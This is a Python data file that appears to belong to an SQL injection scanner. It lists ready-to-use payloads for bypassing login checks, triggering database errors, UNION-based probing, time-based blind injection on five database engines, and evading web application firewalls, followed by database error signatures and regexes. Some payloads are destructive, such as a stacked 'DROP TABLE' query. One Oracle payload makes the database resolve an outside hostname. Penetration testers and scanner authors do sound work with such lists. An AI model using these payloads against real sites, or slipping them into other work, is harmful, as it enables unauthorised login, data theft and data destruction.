"""
SQL Injection Payload Dataset
Comprehensive payloads covering:
- Authentication bypass (login forms)
- Error-based detection (all DB types)
- UNION-based extraction
- Time-based blind (all DB types)
- WAF/filter bypass techniques
"""

# ──────────────────────────────────────────────
# AUTH BYPASS — Login form SQL injection
# ──────────────────────────────────────────────
AUTH_BYPASS = [
    # Classic OR-based
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR '1'='1",
    "' OR '1'='1'--",
    "' OR '1'='1'#",
    "' OR ''='",
    "') OR ('1'='1",
    "') OR ('1'='1'--",
    "') OR 1=1--",
    "')) OR 1=1--",
    # Admin-targeted
    "admin'--",
    "admin'#",
    "admin'/*",
    "admin' OR '1'='1",
    "admin' OR '1'='1'--",
    "admin' OR '1'='1'#",
    "admin') OR ('1'='1'--",
    # Value-based
    "1' OR 1=1--",
    "1' OR '1'='1",
    "1') OR '1'='1'--",
    "' OR 1=1/*",
    "' OR 'x'='x",
    "' OR 'a'='a",
    # UNION-based auth bypass
    "' UNION SELECT 1,1,1--",
    "' UNION SELECT NULL,NULL,NULL--",
    # Numeric bypass
    "1 OR 1=1",
    "1 OR 1=1--",
    "1 OR 1=1#",
    # Comment variations
    "' OR 1=1;--",
    "' OR 1=1;#",
    "';--",
    # Double-quote variants
    '" OR 1=1--',
    '" OR "1"="1',
    '" OR ""="',
    # Whitespace alternatives (WAF bypass)
    "'/**/OR/**/1=1--",
    "'%09OR%091=1--",
    # Case variations
    "' oR 1=1--",
    "' Or 1=1--",
]

# ──────────────────────────────────────────────
# ERROR-BASED — Trigger DB error messages
# ──────────────────────────────────────────────
ERROR_BASED = [
    # Basic syntax breakers
    "'",
    '"',
    "')",
    "'))",
    "'))))",
    "`;",
    "\\",
    "%27",
    # Boolean probes
    "1' AND '1'='1",
    "1' AND '1'='2",
    "' AND 1=1--",
    "' AND 1=2--",
    "1 AND 1=1",
    "1 AND 1=2",
    # ORDER BY (column count detection)
    "1' ORDER BY 1--",
    "1' ORDER BY 5--",
    "1' ORDER BY 10--",
    "1' ORDER BY 100--",
    # UNION probes
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT 1,2,3--",
    "' UNION ALL SELECT NULL--",
    "' UNION ALL SELECT NULL,NULL,NULL--",
    # Stacked queries
    "'; SELECT 1--",
    "'; DROP TABLE test--",
    # Function-based error triggers
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
    "' AND UPDATEXML(1,CONCAT(0x7e,VERSION()),1)--",
    "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),0x7e,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a)--",
    # Type confusion
    "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
    "CAST((CHR(95)||CHR(33)||CHR(64)||CHR(35)||CHR(33)||CHR(64)) AS NUMERIC)",
]

# ──────────────────────────────────────────────
# TIME-BASED — Blind SQLi by delay (per DB type)
# ──────────────────────────────────────────────
TIME_BASED = {
    "MySQL": [
        "1' AND SLEEP(3)--",
        "1' AND SLEEP(3)#",
        "1') AND SLEEP(3)--",
        "1' AND (SELECT SLEEP(3))--",
        "1' AND IF(1=1,SLEEP(3),0)--",
        "1' AND BENCHMARK(5000000,SHA1('test'))--",
        "1'; SELECT SLEEP(3)--",
    ],
    "PostgreSQL": [
        "1' AND pg_sleep(3)--",
        "1'; SELECT pg_sleep(3)--",
        "1') AND pg_sleep(3)--",
        "1' AND (SELECT pg_sleep(3))--",
        "1'||(SELECT pg_sleep(3))--",
    ],
    "MSSQL": [
        "1'; WAITFOR DELAY '0:0:3'--",
        "1') WAITFOR DELAY '0:0:3'--",
        "1'; IF (1=1) WAITFOR DELAY '0:0:3'--",
    ],
    "SQLite": [
        "1' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))--",
        "1' OR 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(250000000))))--",
        "1' AND UNICODE(SUBSTR((SELECT sqlite_version()),1,1))>0 AND 1=LIKE('A',UPPER(HEX(RANDOMBLOB(500000000/2))))--",
    ],
    "Oracle": [
        "1' AND DBMS_PIPE.RECEIVE_MESSAGE('a',3)--",
        "1' AND 1=UTL_INADDR.GET_HOST_ADDRESS('sleep.3.seconds.example.com')--",
    ],
}

# ──────────────────────────────────────────────
# DB-SPECIFIC ERROR SIGNATURES
# ──────────────────────────────────────────────
ERROR_SIGNATURES = {
    "MySQL": [
        "you have an error in your sql syntax",
        "warning: mysql",
        "unclosed quotation mark",
        "mysql_fetch",
        "mysql_num_rows",
        "mysql_query",
        "supplied argument is not a valid mysql",
        "mysql server version for the right syntax",
        "mysqlclient",
        "com.mysql.jdbc",
    ],
    "PostgreSQL": [
        "pg_query(): query failed",
        "pgsql_error",
        "error: syntax error at or near",
        "postgresql query failed",
        "pg_exec",
        "unterminated quoted string",
        "invalid input syntax for",
        "org.postgresql",
    ],
    "SQLite": [
        "sqlite_error",
        "sqlite3.operationalerror",
        "sqlite3::query",
        "unrecognized token",
        "sqliteexception",
        "sqlite3_",
        "sqlite error",
        "near \"",
        "sqlitedatabase",
    ],
    "MSSQL": [
        "driver][sql server",
        "ole db provider for sql server",
        "unclosed quotation mark after the character string",
        "microsoft sql native client error",
        "mssql_query",
        "odbc sql server driver",
        "sqlserver jdbc driver",
        "com.microsoft.sqlserver",
    ],
    "Oracle": [
        "ora-01756",
        "ora-00933",
        "oracle error",
        "oracle.jdbc",
        "quoted string not properly terminated",
        "sql command not properly ended",
    ],
    "MSAccess": [
        "microsoft access driver",
        "jet database engine",
        "access database engine",
    ],
    "IBM_DB2": [
        "clir driver",
        "db2 sql error",
        "db2_",
    ],
    "Sybase": [
        "sybase",
        "sybase message",
        "sybase server message",
    ],
    "Generic": [
        "sql syntax",
        "sql error",
        "syntax error",
        "database error",
        "query failed",
        "unexpected end of sql",
        "invalid query",
        "unterminated string",
    ],
}

# ──────────────────────────────────────────────
# WAF BYPASS — Payloads that evade filters
# ──────────────────────────────────────────────
WAF_BYPASS = [
    # Case variation
    "' oR 1=1--",
    "' Or 1=1--",
    "' OR 1=1--",
    # Comment insertion
    "'/**/OR/**/1=1--",
    "' UN/**/ION SEL/**/ECT NULL--",
    "' /*!50000OR*/ 1=1--",
    # URL encoding
    "%27%20OR%201%3D1--",
    "%27%20UNION%20SELECT%20NULL--",
    # Double URL encoding
    "%2527%20OR%201%3D1--",
    # Whitespace alternatives
    "'%09OR%091=1--",
    "'%0aOR%0a1=1--",
    "'%0dOR%0d1=1--",
    # Hex encoding
    "' OR 0x31=0x31--",
    "' OR CHAR(49)=CHAR(49)--",
]

# ──────────────────────────────────────────────
# WHITEWIDOW — SQL Vulnerability Scanner Syntax & Regexes
# ──────────────────────────────────────────────
# WhiteWidow core error-based injection probe list
WHITEWIDOW_PAYLOADS = [
    "'",
    "--",
    ";",
    '"',
    "/*",
    "'/*",
    "'--",
    '"--',
    "';",
    '";',
    "`",
    # WhiteWidow boolean & logic templates
    " AND '1'='1",
    " OR '1'='1",
    " OR NOT '1'='2",
    " AND '1'='1'--",
    " OR '1'='1'--",
    "' OR 1=1--",
    "' OR '1'='1",
]

# WhiteWidow database error signatures (compiled regexes)
import re

WHITEWIDOW_SIGNATURES = {
    "MySQL": [
        re.compile(r"SQL syntax.*MySQL", re.IGNORECASE),
        re.compile(r"Warning.*mysql_.*", re.IGNORECASE),
        re.compile(r"valid mySQL result", re.IGNORECASE),
        re.compile(r"MySqlClient\.", re.IGNORECASE),
        re.compile(r"com\.mysql\.jdbc", re.IGNORECASE),
        re.compile(r"MySQLQueryException", re.IGNORECASE),
    ],
    "PostgreSQL": [
        re.compile(r"PostgreSQL.*ERROR", re.IGNORECASE),
        re.compile(r"Warning.*\Wpg_.*", re.IGNORECASE),
        re.compile(r"valid PostgreSQL result", re.IGNORECASE),
        re.compile(r"Npsql\.", re.IGNORECASE),
        re.compile(r"org\.postgresql", re.IGNORECASE),
        re.compile(r"PSQLException", re.IGNORECASE),
    ],
    "MSSQL": [
        re.compile(r"Driver.* SQL[\-\_\ ]*Server", re.IGNORECASE),
        re.compile(r"OLE DB.* SQL server", re.IGNORECASE),
        re.compile(r"(\W|\A)SQL Server.*Driver", re.IGNORECASE),
        re.compile(r"Warnings.*mssql_.*", re.IGNORECASE),
        re.compile(r"Unclosed quotation mark after the character string", re.IGNORECASE),
        re.compile(r"com\.microsoft\.sqlserver", re.IGNORECASE),
    ],
    "MSAccess": [
        re.compile(r"Microsoft Access Driver", re.IGNORECASE),
        re.compile(r"Jet Database Engine", re.IGNORECASE),
        re.compile(r"Access Database Engine", re.IGNORECASE),
    ],
    "Oracle": [
        re.compile(r"\bORA-?[0-9]{3,5}", re.IGNORECASE),
        re.compile(r"Oracle error", re.IGNORECASE),
        re.compile(r"Oracle.*Driver", re.IGNORECASE),
        re.compile(r"Warning.*\Woci_.*", re.IGNORECASE),
        re.compile(r"Warning.*\Wora_.*", re.IGNORECASE),
        re.compile(r"quoted string not properly terminated", re.IGNORECASE),
    ],
    "IBM_DB2": [
        re.compile(r"CLIR Driver.*DB2", re.IGNORECASE),
        re.compile(r"DB2 SQL error", re.IGNORECASE),
        re.compile(r"\bdb2_\w+\(", re.IGNORECASE),
    ],
    "SQLite": [
        re.compile(r"SQLite\/JDBCDriver", re.IGNORECASE),
        re.compile(r"SQLite\.Exception", re.IGNORECASE),
        re.compile(r"System\.Data\.SQLiteException", re.IGNORECASE),
        re.compile(r"Warning.*sqlite_", re.IGNORECASE),
        re.compile(r"Warning.*SQLite3::", re.IGNORECASE),
        re.compile(r"\[SQLITE_ERROR\]", re.IGNORECASE),
        re.compile(r"sqlite3\.OperationalError", re.IGNORECASE),
        re.compile(r"near \".*?\": syntax error", re.IGNORECASE),
    ],
    "Sybase": [
        re.compile(r"Warning.*sybase", re.IGNORECASE),
        re.compile(r"Sybase message", re.IGNORECASE),
        re.compile(r"Sybase.*Server message.*", re.IGNORECASE),
    ],
}

